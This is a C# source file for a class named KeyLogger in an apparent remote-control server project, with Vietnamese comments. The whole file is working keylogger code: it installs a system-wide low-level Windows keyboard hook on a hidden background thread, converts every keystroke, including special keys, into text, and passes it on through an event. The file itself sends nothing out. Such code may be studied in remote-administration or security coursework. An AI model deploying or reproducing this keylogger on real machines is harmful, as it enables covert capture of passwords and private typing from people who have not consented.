using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Windows.Forms;

namespace RemoteControl.Server
{
    /// <summary>
    /// Keylogger dung low-level keyboard hook (WH_KEYBOARD_LL).
    /// Hook chay tren mot thread rieng co message loop.
    /// </summary>
    public sealed class KeyLogger : IDisposable
    {
        public event Action<string> KeyPressed;

        private const int WH_KEYBOARD_LL = 13;
        private const int WM_KEYDOWN = 0x0100;
        private const int WM_SYSKEYDOWN = 0x0104;
        private const uint WM_QUIT = 0x0012;

        private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool UnhookWindowsHookEx(IntPtr hhk);

        [DllImport("user32.dll")]
        private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr GetModuleHandle(string lpModuleName);

        [DllImport("kernel32.dll")]
        private static extern uint GetCurrentThreadId();

        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool PostThreadMessage(uint idThread, uint msg, IntPtr wParam, IntPtr lParam);

        [DllImport("user32.dll")]
        private static extern int ToUnicode(uint wVirtKey, uint wScanCode, byte[] lpKeyState,
            [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder pwszBuff, int cchBuff, uint wFlags);

        [DllImport("user32.dll")]
        private static extern bool GetKeyboardState(byte[] lpKeyState);

        [StructLayout(LayoutKind.Sequential)]
        private struct KBDLLHOOKSTRUCT
        {
            public uint vkCode;
            public uint scanCode;
            public uint flags;
            public uint time;
            public IntPtr dwExtraInfo;
        }

        private LowLevelKeyboardProc _proc;
        private IntPtr _hookId = IntPtr.Zero;
        private Thread _thread;
        private uint _threadId;
        private volatile bool _running;

        public bool IsRunning
        {
            get { return _running; }
        }

        public void Start()
        {
            if (_running) return;

            _running = true;
            _proc = HookCallback;
            _thread = new Thread(HookThread)
            {
                IsBackground = true,
                Name = "KeyLoggerHook"
            };
            _thread.SetApartmentState(ApartmentState.STA);
            _thread.Start();
        }

        public void Stop()
        {
            if (!_running) return;

            _running = false;
            if (_threadId != 0)
            {
                PostThreadMessage(_threadId, WM_QUIT, IntPtr.Zero, IntPtr.Zero);
            }

            try
            {
                _thread?.Join(1000);
            }
            catch
            {
                // ignore
            }

            _thread = null;
            _threadId = 0;
        }

        private void HookThread()
        {
            _threadId = GetCurrentThreadId();

            using (Process currentProcess = Process.GetCurrentProcess())
            using (ProcessModule currentModule = currentProcess.MainModule)
            {
                _hookId = SetWindowsHookEx(WH_KEYBOARD_LL, _proc,
                    GetModuleHandle(currentModule.ModuleName), 0);
            }

            if (_hookId == IntPtr.Zero)
            {
                _running = false;
                return;
            }

            // Tao hang doi tin nhan de PostThreadMessage co the dung
            Application.DoEvents();

            if (!_running)
            {
                UnhookWindowsHookEx(_hookId);
                _hookId = IntPtr.Zero;
                return;
            }

            Application.Run(); // message loop cho hook

            if (_hookId != IntPtr.Zero)
            {
                UnhookWindowsHookEx(_hookId);
                _hookId = IntPtr.Zero;
            }
        }

        private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
        {
            if (nCode >= 0 && (wParam == (IntPtr)WM_KEYDOWN || wParam == (IntPtr)WM_SYSKEYDOWN))
            {
                KBDLLHOOKSTRUCT info = (KBDLLHOOKSTRUCT)Marshal.PtrToStructure(lParam, typeof(KBDLLHOOKSTRUCT));
                string text = TranslateKey((int)info.vkCode, (int)info.scanCode);
                if (!string.IsNullOrEmpty(text))
                {
                    try
                    {
                        KeyPressed?.Invoke(text);
                    }
                    catch
                    {
                        // ignore
                    }
                }
            }

            return CallNextHookEx(_hookId, nCode, wParam, lParam);
        }

        private static string TranslateKey(int vk, int scan)
        {
            switch (vk)
            {
                case 0x0D: return "\r\n";
                case 0x08: return "[Back]";
                case 0x09: return "[Tab]";
                case 0x1B: return "[Esc]";
                case 0x20: return " ";
                case 0x25: return "[Left]";
                case 0x26: return "[Up]";
                case 0x27: return "[Right]";
                case 0x28: return "[Down]";
                case 0x2E: return "[Del]";
                case 0x2D: return "[Ins]";
                case 0x24: return "[Home]";
                case 0x23: return "[End]";
                case 0x21: return "[PgUp]";
                case 0x22: return "[PgDn]";
                case 0x10:
                case 0x11:
                case 0x12:
                case 0xA0:
                case 0xA1:
                case 0xA2:
                case 0xA3:
                case 0x5B:
                case 0x5C:
                case 0x14:
                case 0x90:
                case 0x91:
                    return null; // bo qua cac phim dieu khien/thay doi
            }

            byte[] keyState = new byte[256];
            GetKeyboardState(keyState);

            StringBuilder sb = new StringBuilder(8);
            int rc = ToUnicode((uint)vk, (uint)scan, keyState, sb, sb.Capacity, 0);
            if (rc > 0)
            {
                string s = sb.ToString(0, rc);
                if (!string.IsNullOrEmpty(s) && char.IsControl(s[0]) && vk != 0x0D) return null;
                return s;
            }

            if (vk >= 0x70 && vk <= 0x7B) return "[F" + (vk - 0x6F) + "]";

            return null;
        }

        public void Dispose()
        {
            Stop();
        }
    }
}
